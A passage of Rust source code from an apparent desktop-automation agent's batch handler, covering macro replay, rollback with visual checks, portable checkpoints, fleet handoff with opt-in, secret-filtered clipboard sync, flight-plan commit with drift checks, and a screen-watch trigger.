                            let since_seq = crate::vision_ring::global_ring().latest_meta().map(|m| m.seq).unwrap_or(0);
                            let res = crate::tools::call(&st_inner, &tool, args).await;
                            let mut out_text = res
                                .pointer("/content/0/text")
                                .and_then(|v| v.as_str())
                                .unwrap_or("")
                                .to_string();
                            if res.get("isError").and_then(|v| v.as_bool()).unwrap_or(false) {
                                return Err(if out_text.is_empty() { res.to_string() } else { out_text });
                            }
                            if let Some(tag) = rebind_tag {
                                if !out_text.is_empty() {
                                    out_text.push(' ');
                                }
                                out_text.push_str(tag);
                            }
                            let dirty = crate::vision_ring::global_ring()
                                .accumulated_tile_mask_since(since_seq)
                                .map(|(_, m)| crate::vision_ring::tile_mask_count(&m))
                                .unwrap_or(0);
                            Ok((out_text, dirty))
                        }
                    },
                )
                .await?;
                crate::vision_ring::global_efficiency().record_macro_local_steps(report.steps_executed as u64);
                // `[W34-01]` Update healed target_ref strictly by step index (never clobbering duplicate refs or persisting roi:).
                let updates = healed_refs.lock().map(|g| g.clone()).unwrap_or_default();
                if self_heal && !updates.is_empty() {
                    let mut changed = false;
                    for (step_idx, new_ref) in updates {
                        if !new_ref.starts_with("roi:") {
                            if let Some(step) = macro_def.steps.get_mut(step_idx) {
                                if step.target_ref.as_deref() != Some(new_ref.as_str()) {
                                    step.target_ref = Some(new_ref);
                                    changed = true;
                                }
                            }
                        }
                    }
                    if changed {
                        let _ = crate::macro_runner::save_macro_with_privacy(
                            &st.cfg.dir,
                            &macro_def,
                        );
                    }
                }
                let summary: Vec<String> = report
                    .results
                    .iter()
                    .map(|r| format!("#{}: {} ({}ms)", r.index + 1, r.tool, r.elapsed_ms))
                    .collect();
                let heal_note = if self_heal || report.healed_steps > 0 {
                    format!(", healed_steps={}", report.healed_steps)
                } else {
                    String::new()
                };
                return Ok(format!(
                    "Macro '{}' completed {} steps locally in {}ms (0 LLM tokens{heal_note}): {}",
                    report.name,
                    report.steps_executed,
                    report.total_ms,
                    summary.join(" -> ")
                ));
            }
            "rollback_last" => {
                let steps = a.get("steps").and_then(|v| v.as_u64()).unwrap_or(3).clamp(1, 20) as usize;
                let verify_visual = a.get("verify_visual").and_then(|v| v.as_bool()).unwrap_or(true);
                let settle_ms = a.get("settle_ms").and_then(|v| v.as_u64()).unwrap_or(350).min(1_500);
                let scope = a.get("scope").and_then(|v| v.as_str()).map(|s| s.trim().to_ascii_lowercase());
                let explicit_batch_id = a.get("batch_id").and_then(|v| {
                    v.as_u64().or_else(|| v.as_str().and_then(|s| s.trim().parse::<u64>().ok()))
                });
                let resolved_batch_id = explicit_batch_id.or_else(|| {
                    if scope.as_deref() == Some("last_batch") {
                        crate::action_journal::global_journal().latest_undoable_batch_id()
                    } else {
                        None
                    }
                });
                let ring = crate::vision_ring::global_ring();
                let _observe=verify_visual.then(||ring.acquire_live());
                let pre_seq = if verify_visual { ring.baseline(160).await.unwrap_or(0) } else { 0 };
                let rb = tokio::task::spawn_blocking(move || {
                    let journal = crate::action_journal::global_journal();
                    if let Some(bid) = resolved_batch_id {
                        journal.rewind_batch_native(bid)
                    } else if scope.as_deref() == Some("last_batch") {
                        crate::action_journal::RollbackReport {
                            requested_steps: 0,
                            rewound_steps: 0,
                            skipped_irreversible: 0,
                            batch_id: None,
                            details: Vec::new(),
                            errors: Vec::new(),
                        }
                    } else {
                        journal.rewind_n_native(steps)
                    }
                })
                .await
                .map_err(|e| format!("rollback_last worker join error: {e}"))?;

                let (visual_verified, visual_verify_reason, visual_changed, dirty_tiles_after_rollback, visual_change_pct) =
                    if verify_visual {
                        if pre_seq == 0 {
                            (false, Some("no_baseline_frame"), None, None, None)
                        } else {
                            if rb.rewound_steps > 0 && settle_ms > 0 {
                                let _ = ring.wait_for_change(pre_seq, None, 1, settle_ms).await;
                            }
                            match ring.accumulated_tile_mask_since(pre_seq){
                                Some((seq,mask)) if seq>pre_seq=>{
                                    let dirty=crate::vision_ring::tile_mask_count(&mask);
                                    let pct=(((dirty as f64)/256.0)*1000.0).round()/10.0;
                                    let verified=dirty>0 && rb.rewound_steps>0;
                                    (verified,(!verified).then_some(if dirty==0{"no_visible_change"}else{"nothing_rewound"}),Some(dirty>0),Some(dirty),Some(pct))
                                }
                                _=>(false,Some("no_fresh_frame"),None,None,None)
                            }
                        }
                    } else {
                        (false, None, None, None, None)
                    };
                let mut payload = json!({
                    "ok": rb.errors.is_empty() && rb.rewound_steps>0 && (!verify_visual || visual_verified),
                    "action": "rollback_last",
                    "batch_id": rb.batch_id,
                    "requested_steps": rb.requested_steps,
                    "rewound_steps": rb.rewound_steps,
                    "skipped_irreversible": rb.skipped_irreversible,
                    "visual_verified": visual_verified,
                    "visual_changed": visual_changed,
                    "dirty_tiles_after_rollback": dirty_tiles_after_rollback,
                    "visual_change_pct": visual_change_pct,
                    "details": rb.details,
                    "errors": rb.errors,
                });
                if let Some(reason) = visual_verify_reason {
                    if let Some(m) = payload.as_object_mut() {
                        m.insert("visual_verify_reason".into(), json!(reason));
                    }
                }
                return Ok(serde_json::to_string_pretty(&payload).unwrap_or_else(|_| payload.to_string()));
            }
            "session_telemetry" => {
                let include_cost_model = a
                    .get("include_cost_model")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                let usd_per_m = a
                    .get("usd_per_million_tokens")
                    .and_then(|v| v.as_f64())
                    .unwrap_or(3.0);
                let payload = json!({
                    "ok": true,
                    "action": "session_telemetry",
                    "efficiency": crate::vision_ring::global_efficiency()
                        .snapshot_json_with_cost_model(include_cost_model, usd_per_m),
                });
                return Ok(serde_json::to_string_pretty(&payload).unwrap_or_else(|_| payload.to_string()));
            }
            "checkpoint_save" => {
                let raw_id = a
                    .get("checkpoint_id")
                    .or_else(|| a.get("task_id"))
                    .or_else(|| a.get("name"))
                    .and_then(|v| v.as_str())
                    .ok_or("checkpoint_save requires 'checkpoint_id' or 'task_id'")?;
                let id = sanitize_portable_cp_id(raw_id)?;
                let completed_step_index = a
                    .get("completed_step_index")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(0) as usize;
                let total_steps = a
                    .get("total_steps")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(0) as usize;
                let target_refs: Vec<String> = a
                    .get("target_refs")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let takeover_delta = a
                    .get("takeover_delta")
                    .and_then(|v| serde_json::from_value::<crate::control::HumanTakeoverDelta>(v.clone()).ok());
                let notes = a.get("notes").and_then(|v| v.as_str()).map(str::to_string);
                let ram_only = crate::privacy::global().is_zero_retention();
                let created_at_ms = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_millis() as u64)
                    .unwrap_or(0);
                let cp = crate::control::PortableCheckpoint {
                    id: id.clone(),
                    source_os: std::env::consts::OS.to_string(),
                    source_computer: st.control.computer().to_string(),
                    completed_step_index,
                    total_steps,
                    target_refs,
                    steer_region: st.control.active_steer_region(),
                    takeover_delta,
                    notes,
                    guardrails_snapshot: crate::safety_gate::global_gate().guardrail_rules(),
                    clipboard_text: None,
                    created_at_ms,
                    ram_only,
                };
                st.control.save_portable_checkpoint(cp.clone());
                if !ram_only {
                    let _ = save_portable_checkpoint_disk(&st.cfg.dir, &cp);
                }
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "checkpoint_save",
                    "checkpoint": cp,
                })
                .to_string());
            }
            "checkpoint_resume" => {
                let now_ms = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_millis() as u64)
                    .unwrap_or(0);
                let mut cp = if let Some(payload_val) = a.get("checkpoint_payload") {
                    let mut parsed: crate::control::PortableCheckpoint =
                        serde_json::from_value(payload_val.clone())
                            .map_err(|e| format!("Invalid checkpoint_payload: {e}"))?;
                    crate::ui::validate_checkpoint_import_bounds(&parsed)?;
                    parsed.id = sanitize_portable_cp_id(&parsed.id)?;
                    let ram_only = crate::privacy::global().is_zero_retention();
                    parsed.ram_only = ram_only;
                    parsed
                } else {
                    let raw_id = a
                        .get("checkpoint_id")
                        .or_else(|| a.get("task_id"))
                        .or_else(|| a.get("name"))
                        .and_then(|v| v.as_str())
                        .ok_or("checkpoint_resume requires 'checkpoint_id', 'task_id', or 'checkpoint_payload'")?;
                    let id = sanitize_portable_cp_id(raw_id)?;
                    st.control
                        .get_portable_checkpoint(&id)
                        .or_else(|| {
                            if crate::privacy::global().is_zero_retention() {
                                None
                            } else {
                                load_portable_checkpoint_disk(&st.cfg.dir, &id)
                            }
                        })
                        .ok_or_else(|| format!("Portable checkpoint '{id}' not found."))?
                };
                // `[W31-03]` Sync any guardrail rules carried in the portable checkpoint.
                let mut synced_guardrails = 0usize;
                for rule in &cp.guardrails_snapshot {
                    if crate::safety_gate::global_gate().set_guardrail_rule(rule.clone()).is_ok() {
                        synced_guardrails += 1;
                    }
                }
                if synced_guardrails > 0 && !crate::privacy::global().is_zero_retention() {
                    let _ = crate::safety_gate::global_gate().save_guardrails_disk(&st.cfg.dir);
                }
                // `[W35-01]` / `[W35-03]` Restore optional one-shot zeroized `clipboard_envelope`
                // (<= 60s TTL, decoupled from `PortableCheckpoint`), or legacy `cp.clipboard_text`,
                // then immediately volatile-zeroize and strip ephemeral bytes before saving/returning `cp`.
                let mut clipboard_synced = false;
                let mut clipboard_envelope_expired = false;
                let mut env_opt: Option<crate::control::ClipboardEnvelope> = a
                    .get("clipboard_envelope")
                    .and_then(|v| serde_json::from_value::<crate::control::ClipboardEnvelope>(v.clone()).ok());
                if !crate::privacy::global().is_zero_retention()
                    && crate::privacy::global().check_frontmost_sensitive().is_none()
                {
                    let candidate_opt: Option<&str> = if let Some(ref env) = env_opt {
                        let max_allowed_exp = now_ms.saturating_add(65_000);
                        if env.expires_at_ms > now_ms && env.expires_at_ms <= max_allowed_exp {
                            Some(env.text.as_str())
                        } else {
                            clipboard_envelope_expired = true;
                            None
                        }
                    } else {
                        cp.clipboard_text.as_deref()
                    };
                    if let Some(clip_txt) = candidate_opt {
                        if !clip_txt.is_empty()
                            && clip_txt.len() <= 16_384
                            && !crate::macro_runner::looks_like_secret_value(clip_txt)
                            && crate::action_journal::redact_summary_str(clip_txt) != "[REDACTED]"
                        {
                            let res = Box::pin(crate::tools::call(
                                st,
                                "Clipboard",
                                json!({"mode": "set", "text": clip_txt}),
                            ))
                            .await;
                            let is_err = res.get("isError").and_then(|v| v.as_bool()).unwrap_or(false);
                            clipboard_synced = !is_err;
                        }
                    }
                }
                if let Some(ref mut env) = env_opt {
                    env.zeroize();
                }
                drop(env_opt);
                cp.redact_ephemeral_fields();
                if a.get("checkpoint_payload").is_some() {
                    st.control.save_portable_checkpoint(cp.clone());
                    if !cp.ram_only {
                        let _ = save_portable_checkpoint_disk(&st.cfg.dir, &cp);
                    }
                }
                // `[W25-01]` Only re-pin steer_region if unexpired, clamping TTL to remaining time <= 60s.
                let mut steer_restored = false;
                if let Some(ref reg) = cp.steer_region {
                    if reg.expires_at_ms > now_ms {
                        let rem_ttl = reg.expires_at_ms.saturating_sub(now_ms).min(60_000);
                        if rem_ttl > 0 {
                            let _ = st.control.set_steer_region(reg.rect, reg.note.clone(), rem_ttl);
                            steer_restored = true;
                        }
                    }
                }
                // `[W25-03]` / `[W27-01]` Live cross-machine resumption when `execute: true` and `steps` are supplied.
                let execute = a.get("execute").and_then(|v| v.as_bool()).unwrap_or(false);
                if execute {
                    if let Some(all_steps) = a.get("steps").and_then(|v| v.as_array()) {
                        let start_idx = compute_checkpoint_resume_start_idx(
                            cp.completed_step_index,
                            a.get("resume_from_step").and_then(|v| v.as_u64()).map(|n| n as usize),
                            all_steps.len(),
                        );
                        let mut rem_steps: Vec<Value> = all_steps[start_idx..].to_vec();
                        let mut rebound_map: std::collections::HashMap<String, [i32; 2]> =
                            std::collections::HashMap::new();
                        let harvested_refs = collect_checkpoint_target_refs(&cp.target_refs, &rem_steps);
                        let rebound_refs: Vec<serde_json::Value> = harvested_refs
                            .iter()
                            .map(|lbl| {
                                let found = resolve_macro_click_target_ref_mac_or_cross(st, lbl);
                                if let Some(loc) = found {
                                    rebound_map.insert(lbl.trim().to_ascii_lowercase(), loc);
                                }
                                serde_json::json!({
                                    "target_ref": lbl,
                                    "rebound": found.is_some(),
                                    "loc": found,
                                })
                            })
                            .collect();
                        let rebound_applied = patch_steps_with_rebound_locs(&mut rem_steps, &rebound_map);
                        let exec_result = if rem_steps.is_empty() {
                            "No remaining steps to execute.".to_string()
                        } else {
                            let mut sub_args = a.clone();
                            if let Some(obj) = sub_args.as_object_mut() {
                                obj.remove("action");
                                obj.remove("execute");
                                obj.remove("checkpoint_payload");
                                obj.remove("resume_from_step");
                                obj.insert("steps".into(), Value::Array(rem_steps.clone()));
                            }
                            Box::pin(run_batch_inner(st, &sub_args)).await?
                        };
                        return Ok(serde_json::json!({
                            "ok": true,
                            "action": "checkpoint_resume",
                            "executed": true,
                            "resumed_on_os": std::env::consts::OS,
                            "resumed_on_computer": st.control.computer(),
                            "resumed_from_step": start_idx,
                            "remaining_steps": rem_steps.len(),
                            "steer_region_restored": steer_restored,
                            "synced_guardrails": synced_guardrails,
                            "clipboard_synced": clipboard_synced,
                            "clipboard_envelope_expired": clipboard_envelope_expired,
                            "rebound_target_refs": rebound_refs,
                            "rebound_applied": rebound_applied > 0,
                            "rebound_patched_steps": rebound_applied,
                            "checkpoint": cp,
                            "execution_result": exec_result,
                        })
                        .to_string());
                    }
                }
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "checkpoint_resume",
                    "executed": false,
                    "resumed_on_os": std::env::consts::OS,
                    "resumed_on_computer": st.control.computer(),
                    "next_step_index": cp.completed_step_index.saturating_add(1),
                    "steer_region_restored": steer_restored,
                    "synced_guardrails": synced_guardrails,
                    "clipboard_synced": clipboard_synced,
                    "clipboard_envelope_expired": clipboard_envelope_expired,
                    "checkpoint": cp,
                })
                .to_string());
            }
            "replay_audit" => {
                let limit = a
                    .get("limit")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(16)
                    .clamp(1, crate::action_journal::MAX_JOURNAL_ENTRIES as u64) as usize;
                let export_macro = a
                    .get("export_macro")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                let save_macro_name = a
                    .get("save_macro_name")
                    .and_then(|v| v.as_str())
                    .map(|s| s.trim())
                    .filter(|s| !s.is_empty());
                let mut out = crate::action_journal::global_journal().replay_audit_json(limit);
                if export_macro || save_macro_name.is_some() {
                    let draft = crate::action_journal::global_journal().compile_macro_draft(limit);
                    if let Some(obj) = out.as_object_mut() {
                        obj.insert("export_macro".into(), serde_json::json!(true));
                        obj.insert("macro_draft".into(), serde_json::Value::Array(draft.clone()));
                    }
                    // `[W29-03]` One-click DVR-to-Macro promotion: compile, secret-redact, and save immediately.
                    if let Some(mname) = save_macro_name {
                        let compiled = crate::macro_runner::compile_macro(mname, &draft)?;
                        let (storage, path_opt) =
                            crate::macro_runner::save_macro_with_privacy(&st.cfg.dir, &compiled)?;
                        if let Some(obj) = out.as_object_mut() {
                            obj.insert(
                                "saved_macro".into(),
                                serde_json::json!({
                                    "name": compiled.name,
                                    "steps": compiled.steps.len(),
                                    "storage": storage,
                                    "path": path_opt.map(|p| p.display().to_string()),
                                }),
                            );
                        }
                    }
                }
                return Ok(out.to_string());
            }
            "queue_append" => {
                let raw_steps = a
                    .get("steps")
                    .and_then(|v| v.as_array())
                    .ok_or("queue_append requires a 'steps' array")?;
                let appended = st.control.append_live_steps(raw_steps.clone());
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "queue_append",
                    "appended": appended,
                    "queue_len": st.control.live_queue_len(),
                })
                .to_string());
            }
            "queue_status" => {
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "queue_status",
                    "queue_len": st.control.live_queue_len(),
                    "state": st.control.state().as_str(),
                })
                .to_string());
            }
            "fleet_handoff" => {
                let target_computer = a
                    .get("target_computer")
                    .or_else(|| a.get("computer"))
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .ok_or("fleet_handoff requires 'target_computer'")?;
                let steps_arr = a
                    .get("steps")
                    .and_then(|v| v.as_array())
                    .cloned()
                    .unwrap_or_default();
                let completed_step_index = a
                    .get("completed_step_index")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(0) as usize;
                let sync_guardrails = a
                    .get("sync_guardrails")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true);
                let execute = a
                    .get("execute")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(!steps_arr.is_empty());
                let raw_cp_id = a
                    .get("checkpoint_id")
                    .or_else(|| a.get("task_id"))
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(str::to_string)
                    .unwrap_or_else(|| {
                        let ts = std::time::SystemTime::now()
                            .duration_since(std::time::UNIX_EPOCH)
                            .map(|d| d.as_millis())
                            .unwrap_or(0);
                        format!("handoff-{ts}")
                    });
                let cp_id = sanitize_portable_cp_id(&raw_cp_id)?;
                let sync_clipboard = a
                    .get("sync_clipboard")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                let explicit_refs: Vec<String> = a
                    .get("target_refs")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|v| v.as_str().map(str::trim).filter(|s| !s.is_empty()).map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let target_refs = collect_checkpoint_target_refs(&explicit_refs, &steps_arr);
                let guardrails_snapshot = if sync_guardrails {
                    crate::safety_gate::global_gate().guardrail_rules()
                } else {
                    Vec::new()
                };
                let created_at_ms = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_millis() as u64)
                    .unwrap_or(0);
                let ram_only = crate::privacy::global().is_zero_retention();
                let clipboard_ttl_ms = a
                    .get("clipboard_ttl_ms")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(30_000)
                    .clamp(1_000, 60_000);
                let mut clipboard_envelope: Option<crate::control::ClipboardEnvelope> = None;
                if sync_clipboard
                    && !ram_only
                    && !crate::privacy::is_system_clipboard_concealed()
                    && crate::privacy::global().check_frontmost_sensitive().is_none()
                {
                    let clip_res = Box::pin(crate::tools::call(st, "Clipboard", json!({"mode": "get"}))).await;
                    let is_err = clip_res.get("isError").and_then(|v| v.as_bool()).unwrap_or(false);
                    if !is_err {
                        if let Some(txt) = clip_res
                            .pointer("/content/0/text")
                            .and_then(|v| v.as_str())
                        {
                            let cleaned = txt.strip_prefix("Clipboard: ").unwrap_or(txt);
                            if !cleaned.is_empty()
                                && cleaned.len() <= 16_384
                                && !crate::macro_runner::looks_like_secret_value(cleaned)
                                && crate::action_journal::redact_summary_str(cleaned) != "[REDACTED]"
                            {
                                clipboard_envelope = Some(crate::control::ClipboardEnvelope {
                                    text: cleaned.to_string(),
                                    expires_at_ms: created_at_ms.saturating_add(clipboard_ttl_ms),
                                });
                            }
                        }
                    }
                }
                let clipboard_attached = clipboard_envelope.is_some();
                // `[W35-01]` / `[W35-03]` PortableCheckpoint is strictly free of clipboard bytes;
                // clipboard travels only in the one-shot zeroized `clipboard_envelope` RPC field.
                let cp = crate::control::PortableCheckpoint {
                    id: cp_id.clone(),
                    source_os: std::env::consts::OS.to_string(),
                    source_computer: st.control.computer().to_string(),
                    completed_step_index,
                    total_steps: steps_arr.len(),
                    target_refs,
                    steer_region: st.control.active_steer_region(),
                    takeover_delta: None,
                    notes: a.get("notes").and_then(|v| v.as_str()).map(str::to_string),
                    guardrails_snapshot: guardrails_snapshot.clone(),
                    clipboard_text: None,
                    created_at_ms,
                    ram_only,
                };
                st.control.save_portable_checkpoint(cp.clone());
                if !ram_only {
                    let _ = save_portable_checkpoint_disk(&st.cfg.dir, &cp);
                }
                let mut resume_payload = serde_json::json!({
                    "action": "checkpoint_resume",
                    "checkpoint_payload": cp,
                    "steps": steps_arr,
                    "execute": execute,
                });
                if let Some(mut env) = clipboard_envelope.take() {
                    if let Some(obj) = resume_payload.as_object_mut() {
                        obj.insert("clipboard_envelope".into(), serde_json::to_value(&env).unwrap_or(Value::Null));
                    }
                    env.zeroize();
                }
                if let Some(rfs) = a.get("resume_from_step").and_then(|v| v.as_u64()) {
                    if let Some(obj) = resume_payload.as_object_mut() {
                        obj.insert("resume_from_step".into(), json!(rfs));
                    }
                }
                let (dispatch_status, remote_result) = if let Some(hub) = crate::client::reach(st).cloned() {
                    match hub.resolve(Some(target_computer)) {
                        Ok(crate::hub::Target::Local) => {
                            let res = Box::pin(run_batch(st, &resume_payload)).await?;
                            ("local_resumed".to_string(), serde_json::Value::String(res))
                        }
                        Ok(crate::hub::Target::Remote(node)) => {
                            let v = hub.forward(&node, "Batch", resume_payload).await;
                            let is_err = v.get("isError").and_then(|x| x.as_bool()).unwrap_or(false);
                            (
                                if is_err { "remote_error".to_string() } else { "remote_dispatched".to_string() },
                                v,
                            )
                        }
                        Err(e) => return Err(format!("fleet_handoff target '{target_computer}': {e}")),
                    }
                } else {
                    ("checkpoint_prepared_no_hub".to_string(), serde_json::Value::Null)
                };
                let handoff_status = serde_json::json!({
                    "checkpoint_id": cp_id,
                    "source_computer": st.control.computer(),
                    "target_computer": target_computer,
                    "status": dispatch_status,
                    "synced_guardrails": guardrails_snapshot.len(),
                    "clipboard_attached": clipboard_attached,
                    "remaining_steps": steps_arr.len(),
                    "timestamp_ms": created_at_ms,
                });
                st.control.set_last_fleet_handoff(handoff_status.clone());
                let _ = st.control.push_session_stream(
                    "fleet",
                    &format!(
                        "[fleet_handoff] {} -> {} (cp={}, guardrails={}, status={})",
                        st.control.computer(),
                        target_computer,
                        cp_id,
                        guardrails_snapshot.len(),
                        dispatch_status
                    ),
                    Some("fleet_handoff".into()),
                );
                return Ok(serde_json::json!({
                    "ok": dispatch_status != "remote_error",
                    "action": "fleet_handoff",
                    "handoff": handoff_status,
                    "remote_result": remote_result,
                })
                .to_string());
            }
            "flight_plan_commit" => {
                if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                    return Err(format!(
                        "[PRIVACY REDACTED] flight_plan_commit blocked while sensitive app '{app}' is frontmost."
                    ));
                }
                let req_plan_id = a
                    .get("plan_id")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty());
                // `[W37-01]` Peek before take so recoverable `app_changed` drift does NOT destroy the plan.
                let peeked = st
                    .control
                    .peek_pending_flight_plan(req_plan_id)
                    .ok_or_else(|| {
                        match req_plan_id {
                            Some(pid) => format!("Pending flight plan '{pid}' not found or expired."),
                            None => "No active pending flight plan to commit.".to_string(),
                        }
                    })?;
                if peeked.has_denied_guardrail {
                    let _ = st.control.take_pending_flight_plan(Some(&peeked.plan_id));
                    clear_flight_plan_overlay_tags(st, &peeked.trajectory_tags);
                    return Err(format!(
                        "Flight plan '{}' contains guardrail-denied steps and cannot be committed.",
                        peeked.plan_id
                    ));
                }
                // `[W35-03]` Pre-commit drift guard & auto-rebind (`verify_targets=true`, `max_drift_px=40`).
                let verify_targets = a.get("verify_targets").and_then(|v| v.as_bool()).unwrap_or(true);
                let max_drift_px = a
                    .get("max_drift_px")
                    .and_then(|v| v.as_i64())
                    .unwrap_or(40)
                    .clamp(0, 2_000) as i32;
                let mut rebound_targets: usize = 0;
                if verify_targets {
                    invalidate_frontmost_app_cache();
                    let cur_app = current_frontmost_app_opt();
                    if let (Some(ref expected_app), Some(ref actual_app)) = (&peeked.source_app, &cur_app) {
                        if !actual_app.eq_ignore_ascii_case(expected_app) {
                            return Ok(serde_json::json!({
                                "ok": false,
                                "action": "flight_plan_commit",
                                "plan_id": peeked.plan_id,
                                "drift_detected": true,
                                "app_changed": true,
                                "expected_app": expected_app,
                                "current_app": actual_app,
                                "max_drift_px": max_drift_px,
                                "drifted_steps": [],
                            })
                            .to_string());
                        }
                    }
                }
                let mut plan = st
                    .control
                    .take_pending_flight_plan(Some(&peeked.plan_id))
                    .ok_or_else(|| format!("Pending flight plan '{}' expired before commit.", peeked.plan_id))?;
                clear_flight_plan_overlay_tags(st, &plan.trajectory_tags);
                if verify_targets {
                    let (rebound_n, drifted_steps) = verify_and_rebind_flight_plan_targets(
                        &mut plan.steps,
                        &plan.preview_targets,
                        max_drift_px,
                        |lbl| resolve_macro_click_target_ref_mac_or_cross(st, lbl),
                    );
                    rebound_targets = rebound_n;
                    if !drifted_steps.is_empty() {
                        return Ok(serde_json::json!({
                            "ok": false,
                            "action": "flight_plan_commit",
                            "plan_id": plan.plan_id,
                            "drift_detected": true,
                            "app_changed": false,
                            "max_drift_px": max_drift_px,
                            "rebound_targets": rebound_targets,
                            "drifted_steps": drifted_steps,
                        })
                        .to_string());
                    }
                }
                let steps_count = plan.steps.len();
                let mut sub_args = Value::Object(plan.batch_options.clone());
                if let (Some(dst), Some(src)) = (sub_args.as_object_mut(), a.as_object()) {
                    for (k, v) in src {
                        if !matches!(
                            k.as_str(),
                            "action" | "plan_id" | "dry_run_preview" | "verify_targets" | "max_drift_px"
                        ) {
                            dst.insert(k.clone(), v.clone());
                        }
                    }
                    dst.insert("steps".into(), Value::Array(plan.steps.clone()));
                }
                let exec_result = Box::pin(run_batch_inner(st, &sub_args)).await?;
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "flight_plan_commit",
                    "plan_id": plan.plan_id,
                    "steps_count": steps_count,
                    "estimated_ms": plan.estimated_ms,
                    "verify_targets": verify_targets,
                    "rebound_targets": rebound_targets,
                    "drift_detected": false,
                    "execution_result": exec_result,
                })
                .to_string());
            }
            "watch_trigger" => {
                if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                    return Err(format!(
                        "[PRIVACY REDACTED] watch_trigger blocked while sensitive app '{app}' is frontmost."
                    ));
                }
                if st.control.state() == crate::control::RunState::Paused {
                    return Ok(serde_json::json!({
                        "ok": true,
                        "action": "watch_trigger",
                        "triggered": false,
                        "paused": true,
                        "waited_ms": 0,
                        "dirty_tiles": 0,
                        "aborted": false,
                        "steered": false,
                        "ocr_unavailable": false,
                        "execution_result": null,
                    })
                    .to_string());
                }
                let timeout_ms = a
                    .get("timeout_ms")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(15_000)
                    .clamp(50, 60_000);
                let min_dirty_tiles = a
                    .get("min_dirty_tiles")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(1)
                    .clamp(1, 256) as u32;
                let settle_ms = a
                    .get("settle_ms")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(0)
                    .clamp(0, 5_000);
                let match_mode_any = a
                    .get("match_mode")
                    .and_then(|v| v.as_str())
                    .map(|s| s.trim().eq_ignore_ascii_case("any"))
                    .unwrap_or(false);
                let region: Option<[i32; 4]> = a
                    .get("region")
                    .and_then(|v| v.as_array())
                    .and_then(|arr| {
                        if arr.len() >= 4 {
                            Some([
                                arr[0].as_i64()? as i32,
                                arr[1].as_i64()? as i32,
                                arr[2].as_i64()? as i32,
                                arr[3].as_i64()? as i32,
                            ])
                        } else {
                            None
                        }
                    });
                let expect_app = a
                    .get("expect_app")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(|s| s.to_ascii_lowercase());
                let expect_window_title = a
                    .get("expect_window_title")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(|s| s.to_ascii_lowercase());
                let expect_ocr = a
                    .get("expect_ocr")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(|s| s.to_ascii_lowercase());
                let has_explicit_predicates =
                    expect_app.is_some() || expect_window_title.is_some() || expect_ocr.is_some();
                let trigger_steps: Vec<Value> = a
                    .get("steps")
                    .and_then(|v| v.as_array())
                    .cloned()
                    .unwrap_or_default();

                let ring = crate::vision_ring::global_ring();
                let start = Instant::now();
                let deadline = start + Duration::from_millis(timeout_ms);
                let _observation=ring.acquire_live();
                let mut since_seq=ring.baseline(timeout_ms.min(160)).await.unwrap_or(0);
                let seen_steer = st.control.current_steer_gen();
                let mut triggered = false;
                let mut dirty_tiles: u32 = 0;
                let mut app_matched: Option<bool> = expect_app.as_ref().map(|_| false);
                let mut title_matched: Option<bool> = expect_window_title.as_ref().map(|_| false);
                let mut ocr_matched: Option<bool> = expect_ocr.as_ref().map(|_| false);
                let mut ocr_unavailable = false;
                let mut aborted = false;
                let mut steered = false;
                let mut paused = false;
                let mut settled_ms: u64 = 0;
                let mut last_ocr_at: Option<Instant> = None;

                loop {
                    if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                        return Err(format!(
                            "[PRIVACY REDACTED] watch_trigger aborted: sensitive app '{app}' became frontmost."
                        ));
                    }
                    if st.control.state() == crate::control::RunState::Paused {
                        paused = true;
                        break;
                    }
                    if crate::interrupt::global().is_aborted() {
                        aborted = true;
                        break;
                    }
                    if st.control.current_steer_gen() != seen_steer || st.control.pending_steer_count() > 0 {
                        steered = true;
                        break;
                    }
                    let now = Instant::now();
                    if now >= deadline {
                        break;
                    }
                    let rem_ms = (deadline - now).as_millis() as u64;
                    let slice_ms = rem_ms.min(100).max(1);
                    let wait_res = tokio::select! {
                        res = ring.wait_for_change(since_seq, region, min_dirty_tiles, slice_ms) => res,
                        _ = st.control.wait_for_steer_since(seen_steer) => {
                            steered = true;
                            None
                        }
                    };
                    // `[W35-01]` Re-check PrivacyGuard, Pause, Abort, and Steer immediately after wake.
                    if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                        return Err(format!(
                            "[PRIVACY REDACTED] watch_trigger aborted: sensitive app '{app}' became frontmost."
                        ));
                    }
